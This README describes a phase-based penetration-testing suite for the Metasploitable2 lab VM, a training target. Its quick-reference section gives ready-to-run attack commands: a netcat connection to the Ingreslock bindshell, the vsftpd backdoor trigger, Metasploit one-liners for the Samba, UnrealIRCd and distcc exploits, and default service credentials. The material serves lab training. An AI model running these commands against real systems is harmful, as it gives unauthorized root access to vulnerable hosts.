<div align="center">

![Metasploit Framework](C:/Users/VICTUS/.gemini/antigravity/brain/48882dce-86dd-47cf-944d-cd219dcd4f63/metasploit_logo_1768041120888.png)

# Metasploitable2 Penetration Testing Suite

**Automated Penetration Testing Framework for Metasploitable2 Lab Environment**

[![Target](https://img.shields.io/badge/Target-Metasploitable2-red)](https://sourceforge.net/projects/metasploitable/)
[![IP](https://img.shields.io/badge/IP-192.168.81.129-blue)]()
[![Platform](https://img.shields.io/badge/Platform-Kali%20Linux-purple)](https://www.kali.org/)
[![Metasploit](https://img.shields.io/badge/Metasploit-Framework-orange)](https://www.metasploit.com/)

*Comprehensive, phase-based penetration testing automation with detailed logging and professional reporting*

</div>

---

## 📋 Table of Contents

- [Overview](#-overview)
- [Features](#-features)
- [Project Structure](#-project-structure)
- [Installation](#-installation)
- [Usage](#-usage)
- [Testing Phases](#-testing-phases)
- [Vulnerability Coverage](#-vulnerability-coverage)
- [Reports & Documentation](#-reports--documentation)
- [Safety & Ethics](#-safety--ethics)
- [Quick Reference](#-quick-reference)
- [License](#-license)

---

## 🎯 Overview

This is a **comprehensive penetration testing automation suite** designed specifically for testing the **Metasploitable2** vulnerable VM in a controlled lab environment. The suite orchestrates a complete penetration test workflow from reconnaissance to exploitation and reporting.

### Key Capabilities

- **Automated Reconnaissance**: Full port scanning, service enumeration, and vulnerability detection
- **Vulnerability Assessment**: Automated analysis with CVE mapping and severity classification
- **Exploitation Framework**: Pre-configured Metasploit resource files for 12+ critical vulnerabilities
- **Professional Reporting**: HTML, Markdown, and executive summary reports
- **Comprehensive Logging**: Detailed audit trails and timestamped activity logs
- **Interactive Controls**: Safety confirmations and manual oversight for exploitation phases

### Target System

- **System**: Metasploitable2
- **IP Address**: `192.168.81.129`
- **Environment**: Authorized Lab Testing Only
- **Risk Level**: CRITICAL (30 open ports, 23 vulnerabilities identified)

---

## ✨ Features

### 🔍 Reconnaissance & Scanning
- Full TCP port scanning (all 65535 ports)
- Service version detection
- OS fingerprinting
- NSE vulnerability scanning
- Protocol-specific enumeration (SMB, HTTP, FTP, SSH, etc.)

### 🎯 Vulnerability Assessment
- CVE database mapping
- Severity classification (Critical, High, Medium, Low)
- Prioritized exploitation recommendations
- Automated vulnerability correlation

### 💥 Exploitation Capabilities
- **6 Critical vulnerabilities** with instant root shell access
- **11 High-severity** exploitation paths
- Pre-configured Metasploit resource files
- Manual exploitation guides
- Default credential testing

### 📊 Reporting & Documentation
- Professional HTML reports with dashboard
- Executive summaries for management
- Technical markdown documentation
- Exploitation methodology guides
- Quick reference cheat sheets

### 🔒 Safety Features
- Target connectivity verification
- Explicit exploitation confirmations
- Comprehensive audit logging
- Phase-based execution control

---

## 📁 Project Structure

```
pentest-metasploitable2/
│
├── 📜 README.md                    # This file
│
├── 📂 scripts/                     # Automation Scripts
│   ├── config.sh                   # Central configuration
│   ├── master.sh                   # Main orchestration script
│   ├── phase1_recon.sh            # Reconnaissance automation
│   ├── phase2_vuln.sh             # Vulnerability assessment
│   ├── phase3_prep.sh             # Exploitation preparation
│   ├── phase4_exploit.sh          # Exploitation execution
│   └── phase5_report.sh           # Report generation
│
├── 📂 recon/                       # Reconnaissance Results
│   ├── nmap_*.txt                 # Nmap scan results
│   ├── nmap_full.xml              # XML format for parsing
│   ├── open_ports.txt             # Port listing
│   └── recon_summary.txt          # Summary report
│
├── 📂 vulns/                       # Vulnerability Analysis
│   ├── vulnerability_summary.txt   # Prioritized vuln list
│   ├── vulnerability_analysis.txt  # Detailed analysis
│   └── known_vulns_db.txt         # CVE database
│
├── 📂 exploits/                    # Exploitation Materials
│   ├── exploitation_methodology.md # Attack methodology
│   ├── quick_reference.txt        # Quick commands
│   ├── resource_files/            # Metasploit resources
│   │   ├── 00_master_exploit.rc   # Master resource file
│   │   ├── 01_vsftpd_backdoor.rc  # vsftpd exploitation
│   │   ├── 02_samba_usermap.rc    # Samba RCE
│   │   ├── 03_unrealircd_backdoor.rc
│   │   └── ... (9 more modules)
│   └── logs/                      # Exploitation logs
│
├── 📂 reports/                     # Generated Reports
│   ├── README.txt                 # Report index
│   ├── pentest_report_*.html      # Professional HTML report
│   ├── pentest_report_*.md        # Technical markdown report
│   └── executive_summary_*.txt    # Executive summary
│
└── 📂 logs/                        # Activity Logs
    ├── pentest_*.log              # Timestamped execution logs
    └── audit_*.log                # Audit trail logs
```

---

## 🚀 Installation

### Prerequisites

```bash
# Kali Linux or compatible penetration testing distribution
# Required tools (should be pre-installed on Kali):
- nmap
- msfconsole (Metasploit Framework)
- netcat
- basic utilities (awk, sed, grep)
```

### Setup

1. **Clone or download this repository**:
```bash
cd ~
git clone <repository-url> pentest-metasploitable2
cd pentest-metasploitable2
```

2. **Set executable permissions**:
```bash
chmod +x scripts/*.sh
```

3. **Verify target connectivity**:
```bash
ping -c 3 192.168.81.129
```

4. **Optional: Customize configuration**:
```bash
# Edit target IP if different
nano scripts/config.sh
# Change: export TARGET_IP="192.168.81.129"
```

---

## 💻 Usage

### Interactive Menu (Recommended)

```bash
cd ~/pentest-metasploitable2/scripts
./master.sh
```

This launches an interactive menu with options to:
- Run individual phases (1-5)
- Execute all phases sequentially
- Check current status
- Review logs

### Command-Line Execution

```bash
# Run specific phase
./master.sh 1              # Phase 1: Reconnaissance
./master.sh 2              # Phase 2: Vulnerability Assessment
./master.sh 3              # Phase 3: Exploitation Prep
./master.sh 4              # Phase 4: Exploitation (requires confirmation)
./master.sh 5              # Phase 5: Report Generation

# Run all phases with prompts
./master.sh all
```

### Individual Phase Scripts

```bash
# Run phases independently
./scripts/phase1_recon.sh       # Reconnaissance
./scripts/phase2_vuln.sh        # Vulnerability Assessment
./scripts/phase3_prep.sh        # Generate resource files
./scripts/phase4_exploit.sh     # Execute exploits
./scripts/phase5_report.sh      # Generate reports
```

---

## 🔄 Testing Phases

### Phase 1: Reconnaissance 🔍

**Duration**: ~5-10 minutes

Performs comprehensive network reconnaissance:
- Quick port scan (top 1000 ports)
- Full port scan (all 65535 ports)
- Service version detection
- OS fingerprinting
- NSE vulnerability scanning
- Protocol-specific enumeration

**Output**:
- `recon/nmap_*.txt` - Scan results
- `recon/open_ports.txt` - Port listing
- `recon/recon_summary.txt` - Summary

### Phase 2: Vulnerability Assessment 🎯

**Duration**: ~2-3 minutes

Analyzes reconnaissance data to identify vulnerabilities:
- CVE mapping
- Severity classification
- Exploit module identification
- Attack prioritization

**Output**:
- `vulns/vulnerability_summary.txt` - Prioritized list
- `vulns/vulnerability_analysis.txt` - Detailed findings
- `vulns/known_vulns_db.txt` - CVE database

### Phase 3: Exploitation Preparation 📝

**Duration**: ~1 minute

Generates Metasploit resource files and documentation:
- Creates 12 individual exploit resource files
- Generates master exploitation resource file
- Produces exploitation methodology guide
- Creates quick reference cheat sheet

**Output**:
- `exploits/resource_files/*.rc` - Metasploit resources
- `exploits/exploitation_methodology.md` - Attack guide
- `exploits/quick_reference.txt` - Quick commands

### Phase 4: Exploitation 💥

**Duration**: ~5-10 minutes

**⚠️ REQUIRES EXPLICIT CONFIRMATION**

Executes exploitation attempts against identified vulnerabilities:
- Automatic exploitation via Metasploit
- Session management
- Post-exploitation enumeration
- Results logging

**Exploits Attempted**:
1. vsftpd 2.3.4 backdoor (CVE-2011-2523)
2. Samba usermap_script (CVE-2007-2447)
3. UnrealIRCd backdoor (CVE-2010-2075)
4. DistCC daemon (CVE-2004-2687)
5. Ingreslock backdoor (direct shell)
6. ... and more

**Output**:
- `exploits/logs/exploitation_results.log` - Detailed results
- `exploits/logs/exploitation_summary.txt` - Summary

### Phase 5: Reporting 📊

**Duration**: ~1-2 minutes

Generates professional penetration testing reports:
- HTML report with dashboard
- Markdown technical report
- Executive summary
- Metrics and statistics

**Output**:
- `reports/pentest_report_*.html` - HTML report
- `reports/pentest_report_*.md` - Markdown report
- `reports/executive_summary_*.txt` - Executive summary

---

## 🐛 Vulnerability Coverage

### Critical Severity (6 Vulnerabilities)

| Port | Service | Vulnerability | CVE | Impact |
|------|---------|--------------|-----|--------|
| 21 | vsftpd 2.3.4 | Backdoor Command Execution | CVE-2011-2523 | Remote Root Shell |
| 139/445 | Samba 3.0.20 | usermap_script RCE | CVE-2007-2447 | Remote Root Shell |
| 6667 | UnrealIRCd | Backdoor Command Execution | CVE-2010-2075 | Remote Root Shell |
| 3632 | distccd | Unauthenticated RCE | CVE-2004-2687 | Remote Command Execution |
| 1524 | Ingreslock | Bindshell Backdoor | N/A | Remote Root Shell |
| 8180 | Tomcat | Manager Default Credentials | N/A | Remote Code Execution |

### High Severity (11 Vulnerabilities)

- Java RMI Registry exploitation
- PostgreSQL weak authentication
- MySQL root access (no password)
- R-Services (rsh/rlogin/rexec)
- NFS share exposure
- VNC weak password
- Telnet weak credentials
- *...and more*

---

## 📚 Reports & Documentation

### Generated Reports

#### 1. HTML Report (`pentest_report_*.html`)
- Professional dashboard with metrics
- Vulnerability details with severity ratings
- Executive summary section
- Exploitation results
- Remediation recommendations
- Browser-ready, print-friendly

#### 2. Markdown Report (`pentest_report_*.md`)
- Technical detailed report
- Command-line friendly
- Git-compatible documentation
- Full technical details

#### 3. Executive Summary (`executive_summary_*.txt`)
- Management-friendly format
- Key metrics and findings
- Action items checklist
- Risk assessment

### Pre-Generated Documentation

- **Exploitation Methodology** (`exploits/exploitation_methodology.md`): Step-by-step attack guide
- **Quick Reference** (`exploits/quick_reference.txt`): One-liner commands and credentials
- **Vulnerability Analysis** (`vulns/vulnerability_analysis.txt`): Detailed vulnerability information
- **Recon Summary** (`recon/recon_summary.txt`): Port and service enumeration

---

## 🔒 Safety & Ethics

### ⚠️ IMPORTANT DISCLAIMERS

> [!CAUTION]
> **AUTHORIZED TESTING ONLY**
> 
> This toolkit is designed for **authorized penetration testing** in controlled lab environments only. Unauthorized access to computer systems is illegal.

> [!WARNING]
> **Legal Considerations**
> 
> - Only test systems you own or have explicit written permission to test
> - Verify target IP before running any commands
> - Maintain detailed audit logs of all activities
> - Follow responsible disclosure practices

### Built-in Safety Features

1. **Target Verification**: Connectivity check before each phase
2. **Explicit Confirmations**: Manual approval required for Phase 4 (Exploitation)
3. **Audit Logging**: Complete timestamped activity logs
4. **IP Validation**: Configuration file prevents accidental targeting
5. **Phase Isolation**: Can run reconnaissance without exploitation

### Ethical Guidelines

- ✅ **DO**: Test in isolated lab environments
- ✅ **DO**: Document all findings responsibly
- ✅ **DO**: Practice responsible disclosure
- ✅ **DO**: Keep systems isolated from production networks
- ❌ **DON'T**: Test unauthorized systems
- ❌ **DON'T**: Use findings maliciously
- ❌ **DON'T**: Share exploits publicly without context

---

## 🎓 Quick Reference

### Instant Access Commands

```bash
# Direct root shells (no Metasploit required)
nc 192.168.81.129 1524                    # Ingreslock backdoor

# vsftpd manual exploitation
telnet 192.168.81.129 21
USER backdoored:)
PASS anything
# Then: nc 192.168.81.129 6200
```

### Metasploit One-Liners

```bash
# vsftpd backdoor
msfconsole -x "use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS 192.168.81.129; exploit"

# Samba usermap_script
msfconsole -x "use exploit/multi/samba/usermap_script; set RHOSTS 192.168.81.129; set LHOST eth0; exploit"

# UnrealIRCd backdoor
msfconsole -x "use exploit/unix/irc/unreal_ircd_3281_backdoor; set RHOSTS 192.168.81.129; set LHOST eth0; exploit"

# DistCC exploitation
msfconsole -x "use exploit/unix/misc/distcc_exec; set RHOSTS 192.168.81.129; set LHOST eth0; exploit"
```

### Using Resource Files

```bash
# Run master exploitation (all exploits)
msfconsole -r exploits/resource_files/00_master_exploit.rc

# Run individual exploit
msfconsole -r exploits/resource_files/01_vsftpd_backdoor.rc
```

### Default Credentials

| Service | Username | Password |
|---------|----------|----------|
| SSH | msfadmin | msfadmin |
| Tomcat | tomcat | tomcat |
| PostgreSQL | postgres | postgres |
| MySQL | root | *(blank)* |
| VNC | N/A | password |

---

## 📊 Assessment Metrics

Based on most recent scan:

```
Target System:       192.168.81.129 (Metasploitable2)
Open Ports:          30
Total Vulnerabilities: 23
├─ Critical:         6
├─ High:            11
├─ Medium:           5
└─ Low:              1

Successful Exploits: 6
Risk Level:          CRITICAL
```

---

## 🛠️ Troubleshooting

### Target Not Reachable

```bash
# Verify VM is running
ping 192.168.81.129

# Check network configuration
ifconfig eth0
route -n

# Verify VM network adapter settings (NAT/Bridged/Host-Only)
```

### Metasploit Issues

```bash
# Update Metasploit
sudo msfupdate

# Rebuild database
sudo msfdb reinit

# Check PostgreSQL service
sudo systemctl status postgresql
```

### Permission Errors

```bash
# Make scripts executable
chmod +x scripts/*.sh

# Check directory permissions
ls -la ~/pentest-metasploitable2
```

---

## 🤝 Contributing

This is an educational penetration testing framework. Contributions are welcome for:

- Additional vulnerability modules
- Improved reporting templates
- Enhanced automation scripts
- Documentation improvements

**Please ensure all contributions:**
- Follow ethical hacking guidelines
- Include proper documentation
- Test thoroughly in lab environments
- Do not include actual exploit code for zero-days

---

## 📖 Resources & References

### Official Documentation
- [Metasploit Framework](https://docs.metasploit.com/)
- [Metasploitable2 Guide](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap Reference](https://nmap.org/book/man.html)

### CVE References
- [CVE-2011-2523 (vsftpd)](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2011-2523)
- [CVE-2007-2447 (Samba)](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2007-2447)
- [CVE-2010-2075 (UnrealIRCd)](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2010-2075)
- [CVE-2004-2687 (DistCC)](https://nvd.nist.gov/vuln/detail/CVE-2004-2687)

### Learning Resources
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [Penetration Testing Execution Standard](http://www.pentest-standard.org/)
- [NIST Cybersecurity Framework](https://www.nist.gov/cyberframework)

---

## 📄 License

This project is provided for **educational and authorized testing purposes only**.

```
THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT.

Use of this software for attacking targets without prior mutual consent is
illegal. It is the end user's responsibility to obey all applicable local,
state, and federal laws.

Developers assume no liability and are not responsible for any misuse or
damage caused by this program.
```

---

## 📞 Contact & Support

For questions, issues, or improvements:

- **Author**: Authorized Penetration Tester
- **Target Environment**: Metasploitable2 Lab
- **Last Updated**: January 10, 2026

---

<div align="center">

### ⚡ Happy (Ethical) Hacking! ⚡

**Remember: With great power comes great responsibility**

![Made for Kali](https://img.shields.io/badge/Made%20for-Kali%20Linux-blue)
![Metasploit](https://img.shields.io/badge/Powered%20by-Metasploit-orange)
![Ethical Hacking](https://img.shields.io/badge/Ethical-Hacking-green)

</div>
